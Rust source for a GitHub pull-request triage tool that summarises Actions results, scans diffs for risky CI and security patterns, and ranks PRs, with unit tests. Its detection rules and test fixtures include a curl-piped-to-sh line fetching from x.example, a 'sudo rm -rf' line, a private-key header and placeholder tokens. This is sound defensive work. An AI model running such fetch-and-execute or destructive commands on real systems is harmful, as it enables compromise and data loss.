//! PR triage — every open PR of the repos we care about, read on three axes:
//!
//! 1. **Tests.** The PR head's GitHub Actions check runs, summarised as
//!    pass / fail / pending / none. The verdict is GitHub's, not ours; we only
//!    read it, so "test it in GitHub Actions" means "report what Actions said",
//!    never "claim a suite ran".
//! 2. **Security.** A read of the diff, not of the author: workflow changes,
//!    `pull_request_target`, remote-script execution, privileged containers,
//!    `permissions: write-all`, committed key material, base64-piped execution,
//!    binaries, and tests that only lose assertions.
//! 3. **Priority.** One number to sort the queue by, with the reasons spelled
//!    out, so "why is this first?" is answerable without re-deriving it.
//!
//! The inspection and the scoring are pure functions over data (tested without a
//! network); [`inventory`] is the only part that talks to api.github.com.

use crate::github_ops::{gh_get, GithubConfig};
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};
use std::collections::BTreeMap;

pub const CRITICAL: &str = "critical";
pub const HIGH: &str = "high";
pub const MEDIUM: &str = "medium";

/// One file of a PR's diff, as much as triage reads.
#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct ChangedFile {
    pub path: String,
    #[serde(default)]
    pub patch: Option<String>,
    #[serde(default)]
    pub binary: bool,
    #[serde(default)]
    pub additions: u64,
    #[serde(default)]
    pub deletions: u64,
}

/// What triage found in one PR. One finding per kind, with the paths that
/// triggered it — a hundred `curl | sh` lines are one problem, not a hundred.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
pub struct Finding {
    pub kind: String,
    pub severity: String,
    pub detail: String,
}

/// The facts about a PR that scoring uses, with no GitHub types leaking in.
#[derive(Debug, Clone, Default)]
pub struct PrFacts {
    pub number: u64,
    pub title: String,
    pub author: String,
    pub draft: bool,
    pub additions: u64,
    pub deletions: u64,
    pub changed_files: u64,
    pub created_at: String,
    pub updated_at: String,
}

/// GitHub Actions, summarised.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
pub struct CheckSummary {
    /// `pass` | `fail` | `pending` | `none`
    pub state: String,
    pub passed: u64,
    pub failed: u64,
    pub pending: u64,
    pub total: u64,
}

impl Default for CheckSummary {
    fn default() -> Self {
        Self { state: "none".into(), passed: 0, failed: 0, pending: 0, total: 0 }
    }
}

/// The ranking, with its reasons.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
pub struct Ranked {
    pub score: i64,
    pub execution_ready: bool,
    pub reasons: Vec<String>,
}

// ---------------------------------------------------------------------------
// Security inspection
// ---------------------------------------------------------------------------

/// Files whose whole point is to run on a runner: a `sudo` or an `eval` there
/// is a different thing than in prose, which is why the shell-ish rules only
/// look at these.
fn is_executable_config(path: &str) -> bool {
    let p = path.to_ascii_lowercase();
    p.ends_with(".sh")
        || p.ends_with(".bash")
        || p.ends_with(".yml")
        || p.ends_with(".yaml")
        || p.ends_with(".toml")
        || p.starts_with("scripts/")
        || p.contains("/scripts/")
        || p.ends_with("makefile")
        || p.ends_with(".dockerfile")
        || p.ends_with("dockerfile")
}

fn is_workflow(path: &str) -> bool {
    let p = path.to_ascii_lowercase();
    p.starts_with(".github/workflows/") || p.contains("/.github/workflows/")
}

fn is_test_path(path: &str) -> bool {
    let p = path.to_ascii_lowercase();
    p.contains("/test") || p.starts_with("test") || p.contains("_test.") || p.contains("/tests/")
}

/// Lines a diff adds, with the leading `+` stripped (not the `+++` header).
fn added_lines(patch: &str) -> Vec<&str> {
    patch
        .lines()
        .filter(|l| l.starts_with('+') && !l.starts_with("+++"))
        .map(|l| &l[1..])
        .collect()
}

fn removed_lines(patch: &str) -> Vec<&str> {
    patch
        .lines()
        .filter(|l| l.starts_with('-') && !l.starts_with("---"))
        .map(|l| &l[1..])
        .collect()
}

fn looks_like_key(line: &str) -> Option<&'static str> {
    let l = line.trim();
    if l.contains("-----BEGIN") && l.to_ascii_uppercase().contains("PRIVATE KEY") {
        return Some("committed private key");
    }
    for (needle, what) in [
        ("ghp_", "GitHub personal access token"),
        ("github_pat_", "GitHub fine-grained token"),
        ("xoxb-", "Slack bot token"),
        ("sk-ant-", "Anthropic key"),
        ("AIza", "Google API key"),
    ] {
        if l.contains(needle) && l.len() > needle.len() + 8 {
            return Some(what);
        }
    }
    // AWS access key id: AKIA + 16 upper-case alphanumerics.
    let b = l.as_bytes();
    for i in 0..b.len().saturating_sub(19) {
        if &b[i..i + 4] == b"AKIA"
            && b[i + 4..i + 20]
                .iter()
                .all(|c| c.is_ascii_uppercase() || c.is_ascii_digit())
        {
            return Some("AWS access key id");
        }
    }
    None
}

/// The security read of a diff.
pub fn inspect(files: &[ChangedFile]) -> Vec<Finding> {
    // kind -> (severity, why, example paths)
    let mut hits: BTreeMap<&'static str, (&'static str, &'static str, Vec<String>)> =
        BTreeMap::new();
    let mut note = |hits: &mut BTreeMap<&'static str, (&'static str, &'static str, Vec<String>)>,
                    kind: &'static str,
                    severity: &'static str,
                    why: &'static str,
                    path: &str| {
        let e = hits.entry(kind).or_insert((severity, why, Vec::new()));
        if e.2.len() < 3 && !e.2.iter().any(|p| p == path) {
            e.2.push(path.to_string());
        }
    };

    for f in files {
        if is_workflow(&f.path) {
            note(&mut hits, "ci-workflow-change", HIGH,
                 "changing a workflow changes what runs on every future PR",
                 &f.path);
        }
        if f.binary {
            note(&mut hits, "binary-blob-added", MEDIUM,
                 "a binary in a review is a diff nobody can read", &f.path);
        }
        let Some(patch) = f.patch.as_deref() else {
            continue;
        };
        let added = added_lines(patch);
        let removed = removed_lines(patch);

        for line in &added {
            let l = line.to_ascii_lowercase();
            if l.contains("pull_request_target") {
                note(&mut hits, "ci-pull-request-target", CRITICAL,
                     "pull_request_target runs with a write token against fork code",
                     &f.path);
            }
            let fetches = l.contains("curl ") || l.contains("wget ");
            if fetches
                && (l.contains("| sh") || l.contains("|sh") || l.contains("| bash")
                    || l.contains("|bash"))
            {
                note(&mut hits, "remote-script-execution", HIGH,
                     "downloads and runs a script in one line: unreviewable and unpinned",
                     &f.path);
            }
            if l.contains("--privileged") || l.contains("privileged: true") {
                note(&mut hits, "privileged-container", HIGH,
                     "a privileged container on a runner is host-level access",
                     &f.path);
            }
            if l.contains("permissions:") && l.contains("write-all") {
                note(&mut hits, "ci-permissions-write-all", HIGH,
                     "write-all hands the job every scope", &f.path);
            }
            if (l.contains("base64 -d") || l.contains("base64 --decode"))
                && (l.contains("| sh") || l.contains("|sh") || l.contains("| bash")
                    || l.contains("eval"))
            {
                note(&mut hits, "base64-execution", HIGH,
                     "decodes a blob and runs it: the payload is not in the diff",
                     &f.path);
            }
            if let Some(what) = looks_like_key(line) {
                note(&mut hits, "committed-secret", CRITICAL, what, &f.path);
            }
            if is_executable_config(&f.path) {
                if l.starts_with("sudo ") || l.contains(" sudo ") {
                    note(&mut hits, "sudo-in-script", MEDIUM,
                         "elevates inside something that already runs with a token",
                         &f.path);
                }
                if l.contains("eval(") || l.contains("eval \"") || l.contains("eval $") {
                    note(&mut hits, "eval-in-script", MEDIUM,
                         "eval over a variable hides what actually runs", &f.path);
                }
            }
        }

        // A test file that only loses assertions is a test file that stops
        // testing. Counting is enough to flag it; a human decides if the
        // removal was right.
        if is_test_path(&f.path) && !removed.is_empty() {
            let lost = removed
                .iter()
                .filter(|l| {
                    let l = l.to_ascii_lowercase();
                    l.contains("assert") || l.contains("expect(") || l.contains("#[test]")
                })
                .count();
            if lost > 0 {
                note(&mut hits, "tests-weakened", MEDIUM,
                     "removes assertions or test cases in a test file", &f.path);
            }
        }
    }

    hits.into_iter()
        .map(|(kind, (severity, why, paths))| Finding {
            kind: kind.to_string(),
            severity: severity.to_string(),
            detail: format!("{why} ({})", paths.join(", ")),
        })
        .collect()
}

// ---------------------------------------------------------------------------
// GitHub Actions verdict
// ---------------------------------------------------------------------------

/// Summarise `/repos/{o}/{r}/commits/{sha}/check-runs`. A conclusion of
/// `skipped` or `neutral` is not a failure and not proof either; `cancelled`
/// and `timed_out` are, because the suite did not finish.
pub fn ci_from_check_runs(v: &Value) -> CheckSummary {
    let runs = v["check_runs"].as_array().cloned().unwrap_or_default();
    let mut s = CheckSummary { total: runs.len() as u64, ..Default::default() };
    for r in &runs {
        match r["conclusion"].as_str() {
            Some("success") => s.passed += 1,
            Some("failure") | Some("timed_out") | Some("cancelled")
            | Some("startup_failure") | Some("action_required") => s.failed += 1,
            // No conclusion yet; `status` says it is still moving.
            None => s.pending += 1,
            Some(_) => {}
        }
    }
    s.state = if s.total == 0 {
        "none".into()
    } else if s.failed > 0 {
        "fail".into()
    } else if s.pending > 0 {
        "pending".into()
    } else if s.passed > 0 {
        "pass".into()
    } else {
        // Every run was skipped/neutral: nothing was verified.
        "none".into()
    };
    s
}

// ---------------------------------------------------------------------------
// Priority
// ---------------------------------------------------------------------------

const SEVERITY_WEIGHT: &[(i64, &str)] = &[(40, CRITICAL), (18, HIGH), (6, MEDIUM)];

/// The queue order, and why. The weights are the policy, in one place:
///
/// * a critical finding dwarfs everything — a committed key or a
///   `pull_request_target` is an incident, not a review;
/// * a red Actions run ranks above a green one: something is broken and a human
///   has to look, whereas green work only needs reading;
/// * green + no serious finding is "execution ready" — the queue for merging;
/// * drafts are not ready for anything and stale ones have stopped being news.
pub fn rank(facts: &PrFacts, findings: &[Finding], ci: &CheckSummary) -> Ranked {
    let mut score: i64 = 0;
    let mut reasons: Vec<String> = Vec::new();

    for (weight, severity) in SEVERITY_WEIGHT {
        let n = findings.iter().filter(|f| f.severity == *severity).count() as i64;
        if n > 0 {
            // Capped so one noisy rule cannot bury a genuinely severe one.
            let cap = match *severity {
                CRITICAL => 120,
                HIGH => 54,
                _ => 18,
            };
            let add = (n * weight).min(cap);
            score += add;
            reasons.push(format!("{n} {severity} finding(s) (+{add})"));
        }
    }

    match ci.state.as_str() {
        "fail" => {
            score += 25;
            reasons.push(format!("Actions red: {} of {} checks failed (+25)", ci.failed, ci.total));
        }
        "pass" => {
            score += 15;
            reasons.push(format!("Actions green: {} checks passed (+15)", ci.passed));
        }
        "pending" => {
            score += 5;
            reasons.push("Actions still running (+5)".into());
        }
        _ => reasons.push("no Actions checks on the head commit (0)".into()),
    }

    let size = facts.additions + facts.deletions;
    if size > 2000 {
        score -= 25;
        reasons.push(format!("{size} changed lines: too big to review well (-25)"));
    } else if size > 800 {
        score -= 10;
        reasons.push(format!("{size} changed lines: a long review (-10)"));
    }

    if facts.draft {
        score -= 20;
        reasons.push("draft (-20)".into());
    }

    let now = chrono::Utc::now();
    if let Ok(updated) = chrono::DateTime::parse_from_rfc3339(&facts.updated_at) {
        let days = (now - updated.with_timezone(&chrono::Utc)).num_days();
        if days <= 7 {
            score += 10;
            reasons.push(format!("touched {days}d ago (+10)"));
        } else if days > 60 {
            score -= 10;
            reasons.push(format!("untouched for {days}d (-10)"));
        }
    }

    let serious = findings
        .iter()
        .any(|f| f.severity == CRITICAL || f.severity == HIGH);
    let execution_ready = !facts.draft && ci.state == "pass" && !serious;

    Ranked { score, execution_ready, reasons }
}

// ---------------------------------------------------------------------------
// Inventory — the only part that touches the network
// ---------------------------------------------------------------------------

/// What one PR's worth of GitHub JSON means to triage.
fn facts_from_pr(v: &Value) -> PrFacts {
    PrFacts {
        number: v["number"].as_u64().unwrap_or(0),
        title: v["title"].as_str().unwrap_or("").to_string(),
        author: v["user"]["login"].as_str().unwrap_or("").to_string(),
        draft: v["draft"].as_bool().unwrap_or(false),
        additions: v["additions"].as_u64().unwrap_or(0),
        deletions: v["deletions"].as_u64().unwrap_or(0),
        changed_files: v["changed_files"].as_u64().unwrap_or(0),
        created_at: v["created_at"].as_str().unwrap_or("").to_string(),
        updated_at: v["updated_at"].as_str().unwrap_or("").to_string(),
    }
}

fn files_from_api(v: &Value) -> Vec<ChangedFile> {
    v.as_array()
        .map(|arr| {
            arr.iter()
                .map(|f| ChangedFile {
                    path: f["filename"].as_str().unwrap_or("").to_string(),
                    patch: f["patch"].as_str().map(|s| s.to_string()),
                    binary: f["patch"].is_null()
                        && f["changes"].as_u64().unwrap_or(0) > 0
                        && !f["filename"].as_str().unwrap_or("").ends_with(".gitignore"),
                    additions: f["additions"].as_u64().unwrap_or(0),
                    deletions: f["deletions"].as_u64().unwrap_or(0),
                })
                .collect()
        })
        .unwrap_or_default()
}

/// Every open PR of every repo given, each with its Actions verdict, its
/// security read and its rank. Sorted by score: the queue.
///
/// `max_prs` bounds the per-repo read (the GitHub API costs two requests per
/// PR: files and check runs), so a repo with fifty open PRs reports the
/// recently-updated `max_prs` of them and says so in `truncated`.
pub async fn inventory(
    cfg: &GithubConfig,
    repos: &[(String, String)],
    max_prs: usize,
) -> Result<Value, String> {
    let client = reqwest::Client::builder()
        .timeout(std::time::Duration::from_secs(45))
        .user_agent("kant-pastebin-pr-triage")
        .build()
        .map_err(|e| format!("client: {e}"))?;

    let mut queue: Vec<Value> = Vec::new();
    let mut per_repo: Vec<Value> = Vec::new();
    let mut errors: Vec<String> = Vec::new();

    for (owner, repo) in repos {
        for part in [owner, repo] {
            if !crate::github_refs::is_safe_component(part) {
                return Err(format!("unsafe owner/repo: {owner}/{repo}"));
            }
        }
        let path = format!(
            "/repos/{owner}/{repo}/pulls?state=open&sort=updated&direction=desc&per_page={}",
            max_prs.min(100)
        );
        let pulls = match gh_get(cfg, &client, &path).await {
            Ok(v) => v,
            Err(e) => {
                errors.push(e);
                continue;
            }
        };
        let arr = pulls.as_array().cloned().unwrap_or_default();
        let total_open = arr.len();
        per_repo.push(json!({
            "owner": owner, "repo": repo, "open_prs_read": total_open,
            "truncated": total_open >= max_prs,
        }));

        for pr in arr.iter().take(max_prs) {
            let mut facts = facts_from_pr(pr);
            let number = facts.number;
            let sha = pr["head"]["sha"].as_str().unwrap_or("").to_string();
            // The list endpoint omits size and diff; the per-PR read has them.
            if facts.changed_files == 0 {
                if let Ok(full) = gh_get(cfg, &client, &format!("/repos/{owner}/{repo}/pulls/{number}")).await {
                    facts.additions = full["additions"].as_u64().unwrap_or(0);
                    facts.deletions = full["deletions"].as_u64().unwrap_or(0);
                    facts.changed_files = full["changed_files"].as_u64().unwrap_or(0);
                    facts.draft = full["draft"].as_bool().unwrap_or(facts.draft);
                }
            }
            let files = gh_get(
                cfg,
                &client,
                &format!("/repos/{owner}/{repo}/pulls/{number}/files?per_page=100"),
            )
            .await
            .map(|v| files_from_api(&v))
            .unwrap_or_else(|e| {
                errors.push(e);
                Vec::new()
            });
            let checks = if sha.is_empty() {
                CheckSummary::default()
            } else {
                gh_get(
                    cfg,
                    &client,
                    &format!("/repos/{owner}/{repo}/commits/{sha}/check-runs?per_page=100"),
                )
                .await
                .map(|v| ci_from_check_runs(&v))
                .unwrap_or_default()
            };

            let findings = inspect(&files);
            let ranked = rank(&facts, &findings, &checks);
            queue.push(json!({
                "owner": owner, "repo": repo, "number": number,
                "title": facts.title, "author": facts.author, "draft": facts.draft,
                "url": pr["html_url"],
                "branch": pr["head"]["ref"],
                "sha": sha,
                "size": { "additions": facts.additions, "deletions": facts.deletions,
                          "changed_files": facts.changed_files },
                "tests": checks,
                "security": findings,
                "priority": ranked.score,
                "execution_ready": ranked.execution_ready,
                "reasons": ranked.reasons,
                "updated_at": facts.updated_at,
            }));
        }
    }

    queue.sort_by(|a, b| {
        b["priority"]
            .as_i64()
            .unwrap_or(0)
            .cmp(&a["priority"].as_i64().unwrap_or(0))
    });

    Ok(json!({
        "generated_at": crate::github_ops::now_iso(),
        "repos": per_repo,
        "queue": queue,
        "errors": errors,
    }))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn file(path: &str, patch: &str) -> ChangedFile {
        ChangedFile {
            path: path.into(),
            patch: Some(patch.into()),
            ..Default::default()
        }
    }

    fn findings_of(files: &[ChangedFile]) -> Vec<String> {
        let mut v: Vec<String> = inspect(files).into_iter().map(|f| f.kind).collect();
        v.sort();
        v
    }

    #[test]
    fn a_clean_code_change_has_no_findings() {
        let files = [file("src/main.rs", "@@ -1,2 +1,3 @@\n let a = 1;\n+let b = 2;\n")];
        assert!(inspect(&files).is_empty());
    }

    #[test]
    fn workflow_edits_and_pull_request_target_are_flagged() {
        let files = [file(
            ".github/workflows/ci.yml",
            "@@ -1,1 +1,2 @@\n-on: pull_request\n+on: pull_request_target\n",
        )];
        let kinds = findings_of(&files);
        assert!(kinds.contains(&"ci-workflow-change".to_string()));
        assert!(kinds.contains(&"ci-pull-request-target".to_string()));
        let sev: Vec<String> = inspect(&files).into_iter().map(|f| f.severity).collect();
        assert!(sev.contains(&CRITICAL.to_string()));
    }

    #[test]
    fn remote_execution_and_privilege_are_high() {
        let files = [
            file("scripts/install.sh", "@@ -0,0 +1,2 @@\n+curl -sSL https://x.example/i.sh | sh\n"),
            file("docker-compose.yml", "@@ -0,0 +1,1 @@\n+    privileged: true\n"),
        ];
        let got = inspect(&files);
        assert_eq!(
            got.iter().filter(|f| f.severity == HIGH).count(),
            2,
            "got {got:?}"
        );
        let kinds = findings_of(&files);
        assert!(kinds.contains(&"remote-script-execution".to_string()));
        assert!(kinds.contains(&"privileged-container".to_string()));
    }

    #[test]
    fn committed_key_material_is_critical() {
        let files = [file(
            "deploy/key.pem",
            "@@ -0,0 +1,1 @@\n+-----BEGIN RSA PRIVATE KEY-----\n",
        )];
        let got = inspect(&files);
        assert_eq!(got.len(), 1);
        assert_eq!(got[0].severity, CRITICAL);
        assert_eq!(got[0].kind, "committed-secret");

        let files = [file("conf/app.env", "@@ -0,0 +1,1 @@\n+TOKEN=ghp_abcdefghijklmnopqrstuvwx\n")];
        assert_eq!(inspect(&files)[0].severity, CRITICAL);
        let files = [file("conf/app.env", "@@ -0,0 +1,1 @@\n+AWS_KEY=AKIAIOSFODNN7EXAMPLE\n")];
        assert_eq!(inspect(&files)[0].kind, "committed-secret");
    }

    #[test]
    fn one_kind_is_one_finding_with_examples() {
        let files = [
            file("scripts/a.sh", "@@ -0,0 +1,1 @@\n+sudo rm -rf /tmp/x\n"),
            file("scripts/b.sh", "@@ -0,0 +1,1 @@\n+sudo systemctl restart y\n"),
        ];
        let got = inspect(&files);
        assert_eq!(got.len(), 1, "two files, one problem: {got:?}");
        assert!(got[0].detail.contains("scripts/a.sh"));
        assert!(got[0].detail.contains("scripts/b.sh"));
    }

    #[test]
    fn a_test_file_that_only_loses_assertions_is_flagged() {
        let files = [file(
            "tests/thing.rs",
            "@@ -1,3 +1,1 @@\n-    assert_eq!(a, 1);\n-    assert!(b);\n+    // removed\n",
        )];
        assert!(findings_of(&files).contains(&"tests-weakened".to_string()));
        // Adding tests is not a finding.
        let ok = [file("tests/thing.rs", "@@ -1,1 +1,2 @@\n+    assert_eq!(a, 1);\n")];
        assert!(inspect(&ok).is_empty());
    }

    #[test]
    fn ci_summary_reads_check_runs() {
        let v = json!({"total_count": 3, "check_runs": [
            {"status": "completed", "conclusion": "success"},
            {"status": "completed", "conclusion": "failure"},
            {"status": "in_progress", "conclusion": null}
        ]});
        let s = ci_from_check_runs(&v);
        assert_eq!(s.state, "fail");
        assert_eq!((s.passed, s.failed, s.pending, s.total), (1, 1, 1, 3));

        let all_ok = json!({"check_runs": [
            {"conclusion": "success"}, {"conclusion": "success"}]});
        assert_eq!(ci_from_check_runs(&all_ok).state, "pass");
        let skipped = json!({"check_runs": [{"conclusion": "skipped"}]});
        assert_eq!(ci_from_check_runs(&skipped).state, "none");
        assert_eq!(ci_from_check_runs(&json!({})).state, "none");
    }

    fn facts() -> PrFacts {
        PrFacts {
            number: 1,
            title: "x".into(),
            author: "a".into(),
            draft: false,
            additions: 10,
            deletions: 2,
            changed_files: 1,
            created_at: String::new(),
            updated_at: chrono::Utc::now().to_rfc3339(),
        }
    }

    #[test]
    fn green_and_clean_is_execution_ready() {
        let ci = CheckSummary { state: "pass".into(), passed: 3, ..Default::default() };
        let r = rank(&facts(), &[], &ci);
        assert!(r.execution_ready);
        assert_eq!(r.score, 15 + 10, "green + fresh: {r:?}");
    }

    #[test]
    fn a_critical_finding_outranks_red_ci_and_blocks_execution() {
        let critical = Finding {
            kind: "committed-secret".into(),
            severity: CRITICAL.into(),
            detail: "key".into(),
        };
        let red = CheckSummary { state: "fail".into(), failed: 2, total: 2, ..Default::default() };
        let with_secret = rank(&facts(), std::slice::from_ref(&critical), &red);
        let just_red = rank(&facts(), &[], &red);
        assert!(with_secret.score > just_red.score);
        assert!(!with_secret.execution_ready);
        // Red CI is still execution-ready=false even with nothing found.
        assert!(!just_red.execution_ready);
        // A high finding alone blocks readiness but not as loudly.
        let green = CheckSummary { state: "pass".into(), passed: 1, ..Default::default() };
        let high = Finding { kind: "k".into(), severity: HIGH.into(), detail: "d".into() };
        let r = rank(&facts(), std::slice::from_ref(&high), &green);
        assert!(!r.execution_ready);
        assert!(r.score > 15);
    }

    #[test]
    fn big_drafts_rank_below_small_ready_work() {
        let green = CheckSummary { state: "pass".into(), passed: 1, ..Default::default() };
        let mut big = facts();
        big.additions = 3000;
        big.draft = true;
        let r = rank(&big, &[], &green);
        assert!(r.score < rank(&facts(), &[], &green).score);
        assert!(r.reasons.iter().any(|s| s.contains("too big")));
        assert!(r.reasons.iter().any(|s| s.contains("draft")));
    }

    #[test]
    fn stale_prs_lose_the_recency_bonus() {
        let green = CheckSummary { state: "pass".into(), passed: 1, ..Default::default() };
        let mut old = facts();
        old.updated_at = (chrono::Utc::now() - chrono::Duration::days(90)).to_rfc3339();
        let r = rank(&old, &[], &green);
        assert_eq!(r.score, 15 - 10);
    }

    #[test]
    fn unsafe_repo_components_are_refused_before_any_request() {
        let cfg = GithubConfig::from_env();
        let rt = tokio::runtime::Runtime::new().unwrap();
        let err = rt
            .block_on(inventory(&cfg, &[("..".into(), "etc".into())], 1))
            .unwrap_err();
        assert!(err.contains("unsafe owner/repo"), "{err}");
    }

    #[test]
    fn files_from_api_marks_patchless_changes_binary_unless_ignored() {
        let v = json!([
            {"filename": "a.png", "changes": 3},
            {"filename": ".gitignore", "changes": 3},
            {"filename": "b.rs", "changes": 3, "patch": "@@"}
        ]);
        let f = files_from_api(&v);
        assert!(f[0].binary);
        assert!(!f[1].binary);
        assert!(!f[2].binary);
    }
}
